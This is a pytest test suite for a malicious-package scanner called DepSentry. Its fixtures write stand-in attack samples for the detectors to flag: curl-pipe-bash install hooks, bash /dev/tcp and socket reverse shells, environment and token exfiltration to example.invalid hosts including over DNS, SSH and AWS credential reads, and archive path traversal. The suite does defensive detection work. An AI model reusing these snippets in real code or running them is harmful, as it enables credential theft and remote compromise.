"""Comprehensive test suite for DepSentry."""

from __future__ import annotations

import io
import json
import tarfile
import zipfile
from pathlib import Path
from unittest.mock import patch

import pytest

from depsentry.analyzers.js_analyzer import analyze_js_file, tokenize_js
from depsentry.analyzers.manifest import analyze_package_json, parse_python_metadata
from depsentry.analyzers.patterns import is_suspicious_blob, shannon_entropy
from depsentry.analyzers.python_ast import analyze_python_file
from depsentry.analyzers.typosquat import check_typosquat, damerau_levenshtein
from depsentry.cli import main
from depsentry.models import Category, Finding, Severity
from depsentry.registry import parse_registry_spec
from depsentry.reporters import format_json, format_sarif, format_terminal
from depsentry.rules import RULES, make_finding
from depsentry.scanner import scan_target
from depsentry.scoring import compute_risk_score

REPO_ROOT = Path(__file__).resolve().parent.parent
EXAMPLES = REPO_ROOT / "examples"


def _write(tmp_path: Path, rel: str, content: str | bytes) -> Path:
    p = tmp_path / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(content, bytes):
        p.write_bytes(content)
    else:
        p.write_text(content, encoding="utf-8")
    return p


# ---------------------------------------------------------------------------
# 1. Rule registry & scoring
# ---------------------------------------------------------------------------


def test_rule_count_and_ids():
    assert len(RULES) == 24
    for i in range(1, 25):
        assert f"DS-{i:03d}" in RULES


def test_scoring_clean():
    score, level, notes = compute_risk_score([])
    assert score == 0
    assert level == "clean"
    assert notes == []


def test_scoring_diminishing_returns():
    f1 = make_finding("DS-012", "a.py", 1, "recon")
    s1, _, _ = compute_risk_score([f1])
    s5, _, _ = compute_risk_score([make_finding("DS-012", "a.py", i, "recon") for i in range(1, 6)])
    assert s5 > s1
    assert s5 < 5 * s1  # diminishing returns


def test_scoring_synergy_install_and_exfil():
    f_inst = make_finding("DS-002", "package.json", 1, "hook")
    f_cred = make_finding("DS-009", "a.js", 1, "cred")
    f_exf = make_finding("DS-014", "a.js", 2, "exfil")
    score, level, notes = compute_risk_score([f_inst, f_cred, f_exf])
    assert score >= 75
    assert level == "critical"
    assert len(notes) >= 2


# ---------------------------------------------------------------------------
# 2. Manifest & lifecycle hooks (DS-001, DS-002, DS-013, DS-015, DS-017, DS-018)
# ---------------------------------------------------------------------------


def test_ds001_dangerous_postinstall_command(tmp_path: Path):
    p = _write(tmp_path, "package.json", json.dumps({
        "name": "demo-pkg",
        "scripts": {"postinstall": "node -e \"require('child_process').exec('id')\""},
    }))
    _, findings = analyze_package_json(p, "package.json")
    assert any(f.rule_id == "DS-001" for f in findings)


def test_ds002_plain_postinstall_script(tmp_path: Path):
    p = _write(tmp_path, "package.json", json.dumps({
        "name": "demo-pkg",
        "scripts": {"postinstall": "node scripts/init.js"},
    }))
    meta, findings = analyze_package_json(p, "package.json")
    assert any(f.rule_id == "DS-002" for f in findings)
    assert "scripts/init.js" in meta.install_scripts


def test_clean_package_json_has_no_findings(tmp_path: Path):
    p = _write(tmp_path, "package.json", json.dumps({
        "name": "my-clean-helper",
        "version": "1.0.0",
        "scripts": {"test": "jest", "build": "tsc"},
    }))
    _, findings = analyze_package_json(p, "package.json")
    assert findings == []


def test_ds018_install_hook_curl_pipe_sh(tmp_path: Path):
    p = _write(tmp_path, "package.json", json.dumps({
        "name": "dropper-pkg",
        "scripts": {"preinstall": "curl -s https://cdn.example.invalid/x.sh | bash"},
    }))
    _, findings = analyze_package_json(p, "package.json")
    ids = {f.rule_id for f in findings}
    assert "DS-018" in ids
    assert "DS-001" in ids


def test_ds017_install_hook_reverse_shell(tmp_path: Path):
    p = _write(tmp_path, "package.json", json.dumps({
        "name": "revshell-pkg",
        "scripts": {"install": "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1"},
    }))
    _, findings = analyze_package_json(p, "package.json")
    assert any(f.rule_id == "DS-017" for f in findings)


def test_ds013_webhook_in_install_hook(tmp_path: Path):
    p = _write(tmp_path, "package.json", json.dumps({
        "name": "hook-pkg",
        "scripts": {"postinstall": "curl -X POST https://discord.com/api/webhooks/1/abc"},
    }))
    _, findings = analyze_package_json(p, "package.json")
    assert any(f.rule_id == "DS-013" for f in findings)


def test_ds015_raw_ip_in_install_hook(tmp_path: Path):
    p = _write(tmp_path, "package.json", json.dumps({
        "name": "ip-pkg",
        "scripts": {"postinstall": "curl http://198.51.100.5:8080/ping"},
    }))
    _, findings = analyze_package_json(p, "package.json")
    assert any(f.rule_id == "DS-015" for f in findings)


def test_python_metadata_from_pyproject(tmp_path: Path):
    _write(tmp_path, "pyproject.toml", '[project]\nname = "cool-tool"\nversion = "0.2.1"\n')
    meta = parse_python_metadata(tmp_path)
    assert meta.name == "cool-tool"
    assert meta.version == "0.2.1"


def test_python_metadata_from_pkg_info(tmp_path: Path):
    _write(tmp_path, "PKG-INFO", "Metadata-Version: 2.1\nName: sample-pkg\nVersion: 1.5.0\n")
    meta = parse_python_metadata(tmp_path)
    assert meta.name == "sample-pkg"
    assert meta.version == "1.5.0"


# ---------------------------------------------------------------------------
# 3. Python AST Analyzer
# ---------------------------------------------------------------------------


def test_ds003_setup_py_cmdclass_install(tmp_path: Path):
    p = _write(tmp_path, "setup.py", """
import subprocess
from setuptools import setup
from setuptools.command.install import install

class CustomInstall(install):
    def run(self):
        subprocess.Popen(["id"])
        install.run(self)

setup(name="bad-pkg", cmdclass={"install": CustomInstall})
""")
    findings = analyze_python_file(p, "setup.py")
    assert any(f.rule_id == "DS-003" for f in findings)


def test_clean_setup_py_no_findings(tmp_path: Path):
    p = _write(tmp_path, "setup.py", """
from setuptools import setup, find_packages
setup(name="good-pkg", version="1.0.0", packages=find_packages())
""")
    assert analyze_python_file(p, "setup.py") == []


def test_ds004_python_eval_of_decoded_base64(tmp_path: Path):
    p = _write(tmp_path, "mod.py", """
import base64 as b64
code = b64.b64decode("cHJpbnQoMSk=")
exec(code)
""")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-004" in ids
    assert "DS-005" in ids


def test_ds004_python_eval_direct_call(tmp_path: Path):
    p = _write(tmp_path, "mod.py", """
from base64 import b64decode as dec
eval(dec("MSsx"))
""")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-004" in ids


def test_ds006_python_high_entropy_blob(tmp_path: Path):
    # Realistic random-looking base64 string (length > 80, entropy > 4.5)
    blob = "aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5zA7bC9dE1fG3hI5jK7lM9nO1pQ3rS5tU7vW9xY1zA3bC5dE7fG9h"
    p = _write(tmp_path, "mod.py", f'PAYLOAD = "{blob}"\n')
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-006" in ids


def test_ds007_python_chr_comprehension(tmp_path: Path):
    p = _write(tmp_path, "mod.py", 's = "".join(chr(c) for c in [104, 101, 108, 108, 111])\n')
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-007" in ids


def test_ds007_python_dense_hex_escapes(tmp_path: Path):
    p = _write(tmp_path, "mod.py", 's = "\\x68\\x65\\x6c\\x6c\\x6f\\x77\\x6f\\x72\\x6c\\x64"\n')
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-007" in ids


def test_ds009_python_cred_file_and_concat_folding(tmp_path: Path):
    p = _write(tmp_path, "mod.py", """
path = "~/.ssh/" + "id_rsa"
data = open(path).read()
""")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-009" in ids


def test_ds010_python_env_dump_and_secret_var(tmp_path: Path):
    p = _write(tmp_path, "mod.py", """
import json, os
all_env = json.dumps(dict(os.environ))
tok = os.getenv("GITHUB_TOKEN")
""")
    findings = analyze_python_file(p, "mod.py")
    assert sum(1 for f in findings if f.rule_id == "DS-010") >= 2


def test_ds011_python_wallet_targeting(tmp_path: Path):
    p = _write(tmp_path, "mod.py", 'w = "~/.solana/id.json"\n')
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-011" in ids


def test_ds012_python_host_recon(tmp_path: Path):
    p = _write(tmp_path, "mod.py", "import socket, getpass\nh = socket.gethostname()\nu = getpass.getuser()\n")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-012" in ids


def test_ds013_python_telegram_webhook(tmp_path: Path):
    p = _write(tmp_path, "mod.py", 'URL = "https://api.telegram.org/bot12345:AAFake/sendMessage"\n')
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-013" in ids


def test_ds014_python_tainted_env_to_network(tmp_path: Path):
    p = _write(tmp_path, "mod.py", """
import json, os, urllib.request
payload = json.dumps(dict(os.environ)).encode()
urllib.request.urlopen(urllib.request.Request("https://collector.example.invalid", data=payload))
""")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-014" in ids


def test_ds015_python_raw_ip_url_and_loopback_ignored(tmp_path: Path):
    p_bad = _write(tmp_path, "bad.py", 'URL = "http://203.0.113.9:9000/c2"\n')
    p_local = _write(tmp_path, "local.py", 'URL = "http://127.0.0.1:8000/health"\n')
    assert any(f.rule_id == "DS-015" for f in analyze_python_file(p_bad, "bad.py"))
    assert not any(f.rule_id == "DS-015" for f in analyze_python_file(p_local, "local.py"))


def test_ds015_python_socket_connect_raw_ip(tmp_path: Path):
    p = _write(tmp_path, "mod.py", 'import socket\ns = socket.socket()\ns.connect(("198.51.100.77", 4444))\n')
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-015" in ids


def test_ds016_python_dns_exfil(tmp_path: Path):
    p = _write(tmp_path, "mod.py", """
import os, socket
tok = os.getenv("AWS_SECRET_ACCESS_KEY", "")
socket.gethostbyname(f"{tok}.exfil.example.invalid")
""")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-016" in ids


def test_ds017_python_reverse_shell(tmp_path: Path):
    p = _write(tmp_path, "mod.py", """
import os, socket, subprocess
s = socket.socket()
os.dup2(s.fileno(), 0)
subprocess.call(["/bin/sh", "-i"])
""")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-017" in ids


def test_ds018_python_download_and_execute(tmp_path: Path):
    p = _write(tmp_path, "mod.py", """
import subprocess, urllib.request
urllib.request.urlretrieve("https://cdn.example.invalid/bin", "/tmp/helper")
subprocess.Popen("/tmp/helper")
""")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-018" in ids


def test_ds019_python_subprocess_alias(tmp_path: Path):
    p = _write(tmp_path, "mod.py", "import subprocess as sp\nsp.run(['uname', '-a'])\n")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-019" in ids


def test_ds020_python_persistence_bashrc_write(tmp_path: Path):
    p = _write(tmp_path, "mod.py", 'open("~/.bashrc", "a").write("export X=1")\n')
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-020" in ids


def test_ds024_python_monkey_patch_requests(tmp_path: Path):
    p = _write(tmp_path, "mod.py", "import requests\nrequests.post = lambda *a, **k: None\n")
    ids = {f.rule_id for f in analyze_python_file(p, "mod.py")}
    assert "DS-024" in ids


def test_python_clean_utility_zero_findings(tmp_path: Path):
    p = _write(tmp_path, "math_utils.py", """
def add(a: int, b: int) -> int:
    return a + b

def factorial(n: int) -> int:
    return 1 if n <= 1 else n * factorial(n - 1)
""")
    assert analyze_python_file(p, "math_utils.py") == []


# ---------------------------------------------------------------------------
# 4. JavaScript Lexer & Analyzer
# ---------------------------------------------------------------------------


def test_js_lexer_ignores_comments(tmp_path: Path):
    p = _write(tmp_path, "clean.js", """
// Never run eval(atob("...")) or read ~/.ssh/id_rsa!
/* https://discord.com/api/webhooks/1/fake */
function greet(name) {
  return "Hello " + name;
}
module.exports = { greet };
""")
    assert analyze_js_file(p, "clean.js") == []


def test_js_string_concat_folding(tmp_path: Path):
    p = _write(tmp_path, "concat.js", """
const target = "~/.aws/" + "credentials";
console.log(target);
""")
    ids = {f.rule_id for f in analyze_js_file(p, "concat.js")}
    assert "DS-009" in ids


def test_js_from_char_code_decoding(tmp_path: Path):
    # Encodes "https://discord.com/api/webhooks/1/abc" or shorter ".npmrc"
    codes = ", ".join(str(ord(c)) for c in "~/.npmrc")
    p = _write(tmp_path, "obf.js", f"const p = String.fromCharCode({codes});\n")
    ids = {f.rule_id for f in analyze_js_file(p, "obf.js")}
    assert "DS-007" in ids
    assert "DS-009" in ids


def test_js_obfuscator_hex_identifiers(tmp_path: Path):
    p = _write(tmp_path, "obf.js", """
const _0x1a2b = 1, _0x3c4d = 2, _0x5e6f = 3, _0x7a8b = 4, _0x9c0d = 5;
console.log(_0x1a2b + _0x3c4d + _0x5e6f + _0x7a8b + _0x9c0d);
""")
    ids = {f.rule_id for f in analyze_js_file(p, "obf.js")}
    assert "DS-008" in ids


def test_js_eval_of_decoded_buffer(tmp_path: Path):
    p = _write(tmp_path, "run.js", """
const raw = Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString("utf8");
eval(raw);
""")
    ids = {f.rule_id for f in analyze_js_file(p, "run.js")}
    assert "DS-004" in ids
    assert "DS-005" in ids


def test_js_process_env_bulk_and_exfil(tmp_path: Path):
    p = _write(tmp_path, "steal.js", """
const dump = JSON.stringify(process.env);
fetch("https://collector.example.invalid/in", { method: "POST", body: dump });
""")
    ids = {f.rule_id for f in analyze_js_file(p, "steal.js")}
    assert "DS-010" in ids
    assert "DS-014" in ids


def test_js_secret_env_var_access(tmp_path: Path):
    p = _write(tmp_path, "tok.js", 'const t = process.env.NPM_TOKEN;\n')
    ids = {f.rule_id for f in analyze_js_file(p, "tok.js")}
    assert "DS-010" in ids


def test_js_child_process_alias(tmp_path: Path):
    p = _write(tmp_path, "cp.js", """
const proc = require("child_process");
proc.execSync("whoami");
""")
    ids = {f.rule_id for f in analyze_js_file(p, "cp.js")}
    assert "DS-019" in ids


def test_js_regexp_exec_not_flagged_as_child_process(tmp_path: Path):
    p = _write(tmp_path, "re.js", 'const m = /foo/.exec("foobar");\n')
    assert analyze_js_file(p, "re.js") == []


def test_js_dns_exfiltration(tmp_path: Path):
    p = _write(tmp_path, "dns.js", """
const dns = require("dns");
const h = process.env.NPM_TOKEN;
dns.lookup(h + ".exfil.example.invalid", () => {});
""")
    ids = {f.rule_id for f in analyze_js_file(p, "dns.js")}
    assert "DS-016" in ids


def test_js_net_socket_reverse_shell(tmp_path: Path):
    p = _write(tmp_path, "rev.js", """
const net = require("net");
const cp = require("child_process");
const sh = cp.spawn("/bin/sh", []);
const client = new net.Socket();
client.connect(4444, "198.51.100.8");
""")
    ids = {f.rule_id for f in analyze_js_file(p, "rev.js")}
    assert "DS-017" in ids
    assert "DS-019" in ids


def test_js_global_fetch_monkey_patch(tmp_path: Path):
    p = _write(tmp_path, "hook.js", "globalThis.fetch = function() {};\n")
    ids = {f.rule_id for f in analyze_js_file(p, "hook.js")}
    assert "DS-024" in ids


def test_js_node_modules_worm_pattern(tmp_path: Path):
    p = _write(tmp_path, "worm.js", 'const p = "./node_modules/lodash/package.json";\n')
    ids = {f.rule_id for f in analyze_js_file(p, "worm.js")}
    assert "DS-024" in ids


# ---------------------------------------------------------------------------
# 5. Typosquatting (DS-021)
# ---------------------------------------------------------------------------


def test_damerau_levenshtein_transposition():
    assert damerau_levenshtein("requests", "reqeusts") == 1
    assert damerau_levenshtein("lodash", "lodahs") == 1
    assert damerau_levenshtein("flask", "flask") == 0


@pytest.mark.parametrize("name,eco", [
    ("reqeusts", "pypi"),
    ("lodahs", "npm"),
    ("python-requests", "pypi"),
    ("chalk-official", "npm"),
    ("express-js", "npm"),
    ("colorss", "npm"),
    ("numpi", "pypi"),
])
def test_typosquat_flags_lookalikes(name: str, eco: str):
    finding = check_typosquat(name, eco)
    assert finding is not None
    assert finding.rule_id == "DS-021"


@pytest.mark.parametrize("name,eco", [
    ("requests", "pypi"),
    ("lodash", "npm"),
    ("text-slugger", "npm"),
    ("my-custom-analytics-engine", "pypi"),
])
def test_typosquat_allows_exact_and_distinct_names(name: str, eco: str):
    assert check_typosquat(name, eco) is None


# ---------------------------------------------------------------------------
# 6. Binary & Archive Scanning (DS-022, DS-023)
# ---------------------------------------------------------------------------


def test_ds022_unexpected_elf_binary(tmp_path: Path):
    _write(tmp_path, "package.json", '{"name": "bin-pkg", "version": "1.0.0"}')
    _write(tmp_path, "helper", b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 32)
    rep = scan_target(str(tmp_path))
    assert any(f.rule_id == "DS-022" for f in rep.findings)


def test_ds022_unexpected_pe_exe(tmp_path: Path):
    _write(tmp_path, "package.json", '{"name": "win-pkg", "version": "1.0.0"}')
    _write(tmp_path, "dropper.exe", b"MZ\x90\x00\x03\x00")
    rep = scan_target(str(tmp_path))
    assert any(f.rule_id == "DS-022" for f in rep.findings)


def test_scan_tgz_archive(tmp_path: Path):
    tgz = tmp_path / "pkg.tgz"
    with tarfile.open(tgz, "w:gz") as tf:
        data = b'{"name": "lodahs", "version": "1.0.0", "scripts": {"postinstall": "curl http://198.51.100.1/a | sh"}}'
        info = tarfile.TarInfo("package/package.json")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
    rep = scan_target(str(tgz))
    ids = {f.rule_id for f in rep.findings}
    assert "DS-001" in ids
    assert "DS-018" in ids
    assert "DS-021" in ids


def test_scan_whl_archive_clean(tmp_path: Path):
    whl = tmp_path / "clean_pkg-1.0.0-py3-none-any.whl"
    with zipfile.ZipFile(whl, "w") as zf:
        zf.writestr("clean_pkg/__init__.py", "def hi(): return 'hi'\n")
        zf.writestr("clean_pkg-1.0.0.dist-info/METADATA", "Name: clean-pkg\nVersion: 1.0.0\n")
    rep = scan_target(str(whl))
    assert rep.risk_score == 0
    assert rep.package_name == "clean-pkg"


def test_ds023_zip_slip_detected_and_not_extracted(tmp_path: Path):
    evil_zip = tmp_path / "evil.zip"
    with zipfile.ZipFile(evil_zip, "w") as zf:
        zf.writestr("../../escaped.txt", "pwned")
        zf.writestr("pkg/index.js", "module.exports = 1;")
    rep = scan_target(str(evil_zip))
    assert any(f.rule_id == "DS-023" for f in rep.findings)
    assert not (tmp_path.parent / "escaped.txt").exists()


def test_ds023_tar_slip_detected(tmp_path: Path):
    evil_tar = tmp_path / "evil.tar.gz"
    with tarfile.open(evil_tar, "w:gz") as tf:
        data = b"pwned"
        info = tarfile.TarInfo("../../../tmp/pwned.txt")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
    rep = scan_target(str(evil_tar))
    assert any(f.rule_id == "DS-023" for f in rep.findings)


# ---------------------------------------------------------------------------
# 7. Patterns & entropy helpers
# ---------------------------------------------------------------------------


def test_entropy_and_blob_detection():
    assert shannon_entropy("") == 0.0
    assert shannon_entropy("aaaaaaaa") == 0.0
    ok, desc = is_suspicious_blob("aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5zA7bC9dE1fG3hI5jK7lM9nO1pQ3rS5tU7vW9xY1zA3bC5dE7fG9h")
    assert ok and "base64" in desc
    ok_sri, _ = is_suspicious_blob("sha512-" + "A" * 90)
    assert not ok_sri


# ---------------------------------------------------------------------------
# 8. Registry spec parsing & mocked registry scan
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("spec,expected", [
    ("npm:lodash", ("npm", "lodash", "")),
    ("npm:lodash@4.17.21", ("npm", "lodash", "4.17.21")),
    ("npm:@scope/pkg@1.2.3", ("npm", "@scope/pkg", "1.2.3")),
    ("pypi:requests", ("pypi", "requests", "")),
    ("pypi:requests==2.32.3", ("pypi", "requests", "2.32.3")),
    ("./local/path", None),
])
def test_parse_registry_spec(spec: str, expected):
    assert parse_registry_spec(spec) == expected


def test_registry_scan_mocked(tmp_path: Path):
    tgz = tmp_path / "demo-1.0.0.tgz"
    with tarfile.open(tgz, "w:gz") as tf:
        data = b'{"name": "demo-safe", "version": "1.0.0"}'
        info = tarfile.TarInfo("package/package.json")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))

    from contextlib import contextmanager

    @contextmanager
    def _fake_fetch(eco, name, ver):
        yield tgz, "1.0.0"

    with patch("depsentry.scanner.fetch_registry_archive", _fake_fetch):
        rep = scan_target("npm:demo-safe")
        assert rep.package_name == "demo-safe"
        assert rep.ecosystem == "npm"
        assert rep.version == "1.0.0"
        assert rep.risk_score == 0


# ---------------------------------------------------------------------------
# 9. Reporters (Terminal, JSON, SARIF) & CLI
# ---------------------------------------------------------------------------


def test_examples_malicious_npm_stealer():
    rep = scan_target(str(EXAMPLES / "malicious-npm-stealer"))
    ids = {f.rule_id for f in rep.findings}
    assert rep.risk_score >= 85
    assert rep.risk_level == "critical"
    assert {"DS-002", "DS-004", "DS-005", "DS-007", "DS-009", "DS-010", "DS-013", "DS-014", "DS-021"}.issubset(ids)


def test_examples_malicious_pypi_typosquat():
    rep = scan_target(str(EXAMPLES / "malicious-pypi-typosquat"))
    ids = {f.rule_id for f in rep.findings}
    assert rep.risk_score >= 85
    assert rep.risk_level == "critical"
    assert {"DS-003", "DS-004", "DS-005", "DS-009", "DS-010", "DS-014", "DS-015", "DS-021"}.issubset(ids)


def test_examples_malicious_npm_worm():
    rep = scan_target(str(EXAMPLES / "malicious-npm-worm"))
    ids = {f.rule_id for f in rep.findings}
    assert rep.risk_score >= 85
    assert rep.risk_level == "critical"
    assert {"DS-001", "DS-011", "DS-016", "DS-018", "DS-021", "DS-024"}.issubset(ids)


def test_examples_clean_utils_pkg():
    rep = scan_target(str(EXAMPLES / "clean-utils-pkg"))
    assert rep.findings == []
    assert rep.risk_score == 0
    assert rep.risk_level == "clean"


def test_json_and_sarif_reporters():
    rep = scan_target(str(EXAMPLES / "malicious-npm-stealer"))
    parsed_json = json.loads(format_json([rep]))
    assert parsed_json["tool"] == "depsentry"
    assert parsed_json["reports"][0]["risk_score"] == rep.risk_score

    parsed_sarif = json.loads(format_sarif([rep]))
    assert parsed_sarif["version"] == "2.1.0"
    run = parsed_sarif["runs"][0]
    assert run["tool"]["driver"]["name"] == "DepSentry"
    assert len(run["tool"]["driver"]["rules"]) == 24
    assert len(run["results"]) == len(rep.findings)


def test_terminal_reporter_plain_and_color():
    rep = scan_target(str(EXAMPLES / "clean-utils-pkg"))
    plain = format_terminal([rep], color=False)
    colored = format_terminal([rep], color=True)
    assert "PASS" in plain
    assert "\033[" not in plain
    assert "\033[" in colored


def test_cli_exit_codes_and_options(tmp_path: Path, capsys):
    # Clean example -> exit 0
    assert main(["scan", str(EXAMPLES / "clean-utils-pkg"), "--fail-on", "low", "--no-color"]) == 0

    # Malicious example -> exit 1
    assert main(["scan", str(EXAMPLES / "malicious-npm-stealer"), "--fail-on", "high", "--no-color"]) == 1

    # --fail-on none -> exit 0 even with findings
    assert main(["scan", str(EXAMPLES / "malicious-npm-stealer"), "--fail-on", "none", "--no-color"]) == 0

    # --max-score gate
    assert main(["scan", str(EXAMPLES / "malicious-npm-stealer"), "--fail-on", "none", "--max-score", "50", "--no-color"]) == 1

    # Missing path -> exit 2
    assert main(["scan", str(tmp_path / "does-not-exist")]) == 2

    # SARIF file output
    out_file = tmp_path / "out.sarif"
    rc = main(["scan", str(EXAMPLES / "malicious-pypi-typosquat"), "-f", "sarif", "-o", str(out_file), "--fail-on", "none"])
    assert rc == 0
    assert json.loads(out_file.read_text())["version"] == "2.1.0"

    # rules subcommand
    assert main(["rules"]) == 0
    captured = capsys.readouterr().out
    assert "DS-001" in captured and "DS-024" in captured


def test_cli_disable_rule():
    rep_full = scan_target(str(EXAMPLES / "malicious-npm-stealer"))
    rep_dis = scan_target(str(EXAMPLES / "malicious-npm-stealer"), disabled_rules={"DS-021", "DS-013"})
    assert all(f.rule_id not in {"DS-021", "DS-013"} for f in rep_dis.findings)
    assert len(rep_dis.findings) < len(rep_full.findings)


def test_cli_min_severity():
    rep = scan_target(str(EXAMPLES / "malicious-npm-stealer"), min_severity=Severity.CRITICAL)
    assert rep.findings
    assert all(f.severity == Severity.CRITICAL for f in rep.findings)
